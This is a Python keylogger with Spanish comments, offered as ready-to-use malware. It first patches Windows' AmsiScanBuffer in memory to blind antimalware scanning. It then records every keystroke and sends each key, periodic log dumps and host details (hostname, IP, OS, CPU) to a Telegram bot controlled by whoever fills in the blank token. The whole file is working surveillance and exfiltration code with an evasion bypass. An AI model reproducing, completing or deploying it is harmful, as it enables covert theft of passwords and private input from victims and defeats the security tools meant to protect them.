import ctypes
import requests
import threading
import time
from datetime import datetime
import pynput.keyboard
import platform
import socket
import os

# =============================================================================
# FUNCIONES DE EVASIÓN Y BYPASS
# =============================================================================

def evadir_amsi():
    """Parchea en memoria la función AmsiScanBuffer para que siempre retorne limpio."""
    try:
        k32 = ctypes.windll.kernel32
        amsi_lib = k32.LoadLibraryW("amsi.dll")
        if not amsi_lib:
            return False

        direccion_amsi = k32.GetProcAddress(amsi_lib, b"AmsiScanBuffer")
        if not direccion_amsi:
            return False

        parche = b'\x31\xC0\xC3'      # xor eax, eax; ret
        proteccion_antigua = ctypes.c_ulong()

        # PAGE_EXECUTE_READWRITE = 0x40
        k32.VirtualProtect(direccion_amsi, len(parche), 0x40, ctypes.byref(proteccion_antigua))
        ctypes.memmove(direccion_amsi, parche, len(parche))
        k32.VirtualProtect(direccion_amsi, len(parche), proteccion_antigua, ctypes.byref(proteccion_antigua))
        return True
    except Exception as e:
        print(f"No se pudo aplicar el bypass de AMSI: {e}")
        return False

# =============================================================================
# CLASE KEYLOGGER (nombre técnico conservado)
# =============================================================================

class KeyLogger:
    def __init__(self, token_telegram, id_chat_telegram):
        self.token = token_telegram
        self.id_chat = id_chat_telegram

        if not os.path.exists("registros"):
            os.makedirs("registros")
            
        self.archivo_log = f"registros/{datetime.now().strftime('%Y-%m-%d_%H-%M-%S')}.txt"
        self.sesion = requests.Session()
        self.temporizador = None
        self.oyente = None
        self.intervalo_reporte = 60 
        
    def al_presionar(self, tecla):
        """Captura cada tecla pulsada y la registra localmente y en Telegram."""
        try:
            try:
                k = str(tecla.char)
            except AttributeError:
                k = f" [{str(tecla)}] "

            with open(self.archivo_log, 'a') as f:
                f.write(f'{datetime.now().strftime("%H:%M:%S")} - {k}\n')
            
            self.enviar_telegram(k)
        except Exception as e:
            print(f"Error en captura de tecla: {e}")

    def enviar_telegram(self, mensaje):
        """Envía datos a través de la API de Telegram."""
        time.sleep(0.05)  # pausa anti rate‑limiting
        try:
            url = f'https://api.telegram.org/bot{self.token}/sendMessage'
            payload = {'chat_id': self.id_chat, 'text': mensaje}
            self.sesion.post(url, json=payload, timeout=5)
        except Exception as e:
            print(f"Error enviando a Telegram: {e}")

    def reporte_periodico(self):
        """Envía el contenido del archivo de log de forma periódica."""
        try:
            if os.path.exists(self.archivo_log):
                with open(self.archivo_log, 'r') as f:
                    contenido_log = f.read()[-4000:]  # límite de Telegram
                    if contenido_log:
                        mensaje_reporte = f"*Reporte Periódico*\n```\n{contenido_log}\n```"
                        self.enviar_telegram(mensaje_reporte)
        except Exception as e:
            print(f"Error en reporte periódico: {e}")
        finally:
            self.temporizador = threading.Timer(self.intervalo_reporte, self.reporte_periodico)
            self.temporizador.start()

    def iniciar(self):
        """Inicializa el envío de info del sistema, reportes y el listener."""
        info_sistema = (
            f"=== INFO SISTEMA ===\n"
            f"Hostname: {socket.gethostname()}\n"
            f"IP: {socket.gethostbyname(socket.gethostname())}\n"
            f"OS: {platform.system()} {platform.release()}\n"
            f"Arquitectura: {platform.architecture()}\n"
            f"CPU: {platform.processor()}"
        )
        self.enviar_telegram(info_sistema)
        self.reporte_periodico()
        
        self.oyente = pynput.keyboard.Listener(on_press=self.al_presionar)
        self.oyente.start()

    def detener(self):
        """Detiene los hilos y el listener de teclado."""
        if self.temporizador:
            self.temporizador.cancel()
        if self.oyente:
            self.oyente.stop()

# =============================================================================
# EJECUCIÓN PRINCIPAL
# =============================================================================

if __name__ == "__main__":
    # Sustituir con valores reales
    MI_TOKEN = ""
    MI_CHAT_ID = ""

    print("[*] Aplicando configuraciones de evasión...")
    evadir_amsi()

    print(f"[*] Keylogger iniciado en {platform.node()}")
    kl = KeyLogger(MI_TOKEN, MI_CHAT_ID)
    
    try:
        kl.iniciar()
    except KeyboardInterrupt:
        print("\n[*] Saliendo...")
        kl.detener()